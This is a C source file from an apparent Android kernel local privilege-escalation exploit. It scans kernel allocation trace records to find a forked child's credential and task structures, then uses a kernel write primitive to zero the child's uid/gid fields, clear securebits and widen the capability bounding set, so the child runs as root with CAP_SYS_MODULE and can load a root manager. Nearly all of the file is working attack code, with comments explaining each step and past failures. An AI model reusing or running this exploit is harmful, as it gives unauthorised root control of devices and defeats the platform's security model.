/*
 * Credential discovery and the uid-0 patch.
 *
 * prepare_creds() allocates the committed cred with
 * kmem_cache_alloc(cred_jar).  A fork+exec child therefore leaves a record in
 * the kmem ring with the 6.1 layout timer-native uses:
 *
 *   pid @ i-4, site @ i, ptr @ i+8, req @ i+16 (0xb8), alloc @ i+24 (0xc0)
 *
 * The site is a preference, not a requirement: timer-native's proven scanner
 * matches on the size pair alone, and that is what roots this device.
 *
 * The task_struct comes from the parent's fork(): copy_process() ->
 * dup_task_struct() allocates it in the parent's context, so that record
 * carries the parent pid.
 */
#include "wacom.h"

#define CRED_REQ_SIZE 0xb8ULL
#define CRED_ALLOC_SIZE 0xc0ULL

static int scan_cred(const unsigned char *b, size_t n, int pid,
                     unsigned long long *site_out, unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4) {
        unsigned long long ptr, site;

        if (u32le(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64le(b, i);
        if (!is_kernel_ptr(ptr) || u64le(b, i + 8) != CRED_REQ_SIZE ||
            u64le(b, i + 16) != CRED_ALLOC_SIZE)
            continue;
        site = u64le(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        if (!found) {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int task_alloc_size(unsigned long long v)
{
    return v >= TASK_ALLOC_BYTES && v <= TASK_ALLOC_MAX;
}

static int scan_task(const unsigned char *b, size_t n, int pid,
                     unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + 32 <= n; i += 4) {
        unsigned long long site, ptr, req, alloc;

        if (u32le(b, i - 4) != (unsigned)pid)
            continue;
        site = u64le(b, i);
        if ((site & 0x1fffffULL) != TASK_SITE_LOW21)
            continue;
        ptr = u64le(b, i + 8);
        req = u64le(b, i + 16);
        alloc = u64le(b, i + 24);
        if (!is_kernel_ptr(ptr))
            continue;
        if (!task_alloc_size(req) && !task_alloc_size(alloc))
            continue;
        *out = ptr;
        found++;
    }
    return found;
}

/* Fork a child that blocks on fd 3 and reports on fd 4, then execs `wait`. */
static pid_t spawn_wait_child(int cpu, int *go_w, int *st_r)
{
    int go[2] = { -1, -1 }, st[2] = { -1, -1 };
    pid_t p;

    if (pipe(go) != 0 || pipe(st) != 0) {
        if (go[0] >= 0) { close(go[0]); close(go[1]); }
        if (st[0] >= 0) { close(st[0]); close(st[1]); }
        return -1;
    }
    p = fork();
    if (p == 0) {
        int g2, s2;
        char ch;

        close(go[1]);
        close(st[0]);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(125);
        close(go[0]);
        close(st[1]);
        dup2(g2, 3);
        close(g2);
        dup2(s2, 4);
        close(s2);
        pin_cpu(cpu);
        if (read(3, &ch, 1) != 1)
            _exit(126);
        {
            char *const av[] = { (char *)"/proc/self/exe", (char *)"wait", NULL };
            char *const ep[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

            execve("/proc/self/exe", av, ep);
        }
        _exit(127);
    }
    close(go[0]);
    close(st[1]);
    if (p < 0) {
        close(go[1]);
        close(st[0]);
        return -1;
    }
    *go_w = go[1];
    *st_r = st[0];
    return p;
}

int discover_cred(int cpu, unsigned char *raw, size_t cap,
                  pid_t *out_pid, int *out_go, int *out_st,
                  unsigned long long *out_cred, unsigned long long *out_task)
{
    for (int attempt = 0; attempt < 4; attempt++) {
        int go_w = -1, st_r = -1;
        pid_t p;
        unsigned long long site = 0, cred = 0, task = 0;
        int hello = 0, hits;
        long n;

        /* Tracing must start *before* fork: copy_process() allocates the
         * task_struct in the parent's context and the child's exec allocates
         * its committed cred.  Both records have to be in the ring. */
        trace_start();
        p = spawn_wait_child(cpu, &go_w, &st_r);
        if (p < 0) {
            trace_stop();
            return -1;
        }
        if (write(go_w, "A", 1) != 1)
            wlog("[!] cred: go write failed\n");
        usleep(50000);
        trace_stop();
        n = trace_read(cpu, raw, cap);
        hits = n > 0 ? scan_cred(raw, (size_t)n, (int)p, &site, &cred) : 0;
        if (n > 0)
            (void)scan_task(raw, (size_t)n, (int)getpid(), &task);
        wlog("[cred] attempt=%d child=%d raw=%ld hits=%d cred=%#llx\n",
             attempt, (int)p, n, hits, cred);
        if (cred) {
            struct pollfd pf = { .fd = st_r, .events = POLLIN };

            if (poll(&pf, 1, 2000) > 0 &&
                read(st_r, &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO) {
                wlog("[+] cred: child=%d cred=%#llx task=%#llx site_low=%#x recs=%d\n",
                     (int)p, cred, task, (unsigned)(site & 0x1fffff), hits);
                *out_pid = p;
                *out_go = go_w;
                *out_st = st_r;
                *out_cred = cred;
                *out_task = task;
                return 0;
            }
            wlog("[!] cred: heartbeat missing hello=%#x\n", hello);
        }
        close(go_w);
        close(st_r);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return -1;
}

/* ------------------------------------------------------------------ */

/*
 * The child's status is reported over the pipe, not read from /proc.
 *
 * timer-native never reads /proc/<pid>/status from the parent: Uid: in
 * /proc/pid/status is gated by ptrace_may_access(), and the parent has no
 * reason to pass that check on this ROM.  The child reports its own
 * getuid()/geteuid() instead, which is authoritative and needs no permission.
 *
 * So patch_cred cannot poll /proc for progress.  It writes the four uid/gid
 * words once, then the caller wakes the child and reads its report; a lost
 * store shows up as a non-zero uid in that report and is named there.
 */
int patch_caps(unsigned long long cred, int spray);

static int patch_cred_once(unsigned long long cred, int spray)
{
    (void)write_store_retry(cred + CRED_UID, 1, spray, "cred.uid");
    (void)write_store_retry(cred + CRED_UID + 0x08, 1, spray, "cred.gid");
    (void)write_store_retry(cred + CRED_UID + 0x10, 1, spray, "cred.euid");
    (void)write_store_retry(cred + CRED_UID + 0x18, 1, spray, "cred.fsuid");
    return 0;
}

/*
 * Patch the child's real credential, ids and capabilities.
 *
 * The store value is {u16 type=0, u16 code=0, s32 value=0} for the zero word,
 * so four zero stores clear uid/gid, suid/sgid, euid/egid and fsuid/fsgid.
 * Eight bytes at CRED_UID+0, +8, +0x10, +0x18 cover exactly those four pairs,
 * the same four timer-native clears.
 *
 * Capabilities need one extra pair of stores, and the reason is measured:
 * this device's `run` reached uid 0 with `CapPrm/CapEff = 0` and
 * `CapBnd = 0x8000c0`, so `finit_module` was denied and the manager never
 * loaded.  See patch_caps() for the SECBIT_NOROOT explanation and the
 * field+2 stamp.
 *
 * Verification is the child's own report (see main.c and child_report), not
 * /proc: that is what timer-native does and why.
 */
int patch_cred(unsigned long long cred, int spray)
{
    (void)patch_cred_once(cred, spray);
    return patch_caps(cred, spray);
}

/* securebits is the only cred field the profile does not already define
 * (cap_bset is CRED_CAP_BSET in target.h). */
#define CRED_SECUREBITS 0x24U

/*
 * The capability fix, from the measured failure.
 *
 * The recorded `run` reached `[child] woke uid=0 euid=0` but reported
 * `CapPrm: 0 / CapEff: 0 / CapBnd: 0x8000c0`.  `finit_module` needs
 * CAP_SYS_MODULE in *effective*, so `ksud late-load` returned 0 without
 * loading anything and the manager never came up.
 *
 * Android sets SECBIT_NOROOT on the shell domain.  With that bit set,
 * execve() clears permitted and effective for uid 0 -- that is the zero in the
 * log -- so writing permitted/effective before the exec would be wiped again.
 * With the bit clear, the kernel grants `permitted = effective = cap_bset` to
 * a uid-0 process at exec, and that value propagates through every later exec
 * (sh, then ksud).
 *
 * So two stores, not four:
 *
 *   1. zero cred+0x24   -> securebits = 0 (also clears cap_inheritable)
 *   2. stamp cred+0x42  -> cap_bset = 0x000e00050000
 *
 * The stamp starts at field+2 because the 8-byte store is
 * `05 00 0e 00 00 00 00 00`: two bytes into the u64 leaves the cap word as
 * 0x000e00050000, i.e. CAP_SYS_MODULE(16), CAP_SYS_CHROOT(18),
 * CAP_MAC_ADMIN(33), CAP_SYSLOG(34), CAP_WAKE_ALARM(35).  That is the same
 * field+2 trick w61258 uses for its CapBnd write (cred+0x4a on 6.12).
 *
 * The shell's own 0x8000c0 bounding set has no SYS_MODULE, which is why the
 * bounding set itself must be widened here.
 */
int patch_caps(unsigned long long cred, int spray)
{
    (void)write_store_retry(cred + CRED_SECUREBITS, 1, spray, "cap.securebits");
    (void)write_store_retry(cred + CRED_CAP_BSET + 2, 0, spray, "cap.bset");
    return 0;
}
